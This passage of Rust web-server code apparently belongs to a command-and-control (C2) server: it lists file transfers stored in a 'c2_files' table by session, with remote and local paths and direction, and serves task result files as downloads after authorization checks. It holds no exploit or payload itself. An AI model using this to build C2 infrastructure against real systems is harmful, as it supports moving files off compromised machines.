        "SELECT id, session_id, task_id, direction, remote_path, local_path, size_bytes, sha256, created_at FROM c2_files WHERE (? = '' OR session_id = ?) ORDER BY created_at DESC",
    )
    .bind(session_id)
    .bind(session_id)
    .fetch_all(state.db.pool())
    .await
    .map_err(DatabaseError::from)?;
    let mut visible = Vec::new();
    for row in rows {
        if authenticated.0.scope == "all"
            || authorize_session_row(
                &state,
                &authenticated,
                &row.get::<String, _>("session_id"),
            )
            .await
            .is_ok()
        {
            visible.push(row);
        }
    }
    Ok(Json(json!({ "files": visible.iter().map(file_json).collect::<Vec<_>>() })))
}

async fn download_result_file(
    State(state): State<AppState>,
    authenticated: Authenticated,
    Path(id): Path<String>,
) -> Result<Response, ApiError> {
    let row = authorize_task_row(&state, &authenticated, &id).await?;
    let path = row
        .try_get::<Option<String>, _>("result_blob_path")
        .ok()
        .flatten()
        .ok_or_else(|| ApiError::NotFound("result file not found".into()))?;
    let bytes = tokio::fs::read(&path)
        .await
        .map_err(|_| ApiError::NotFound("result file not found".into()))?;
    let mut response = Response::new(Body::from(bytes));
    response.headers_mut().insert(
        header::CONTENT_DISPOSITION,
        HeaderValue::from_static("attachment; filename=\"result.bin\""),
    );
    Ok(response.into_response())
}
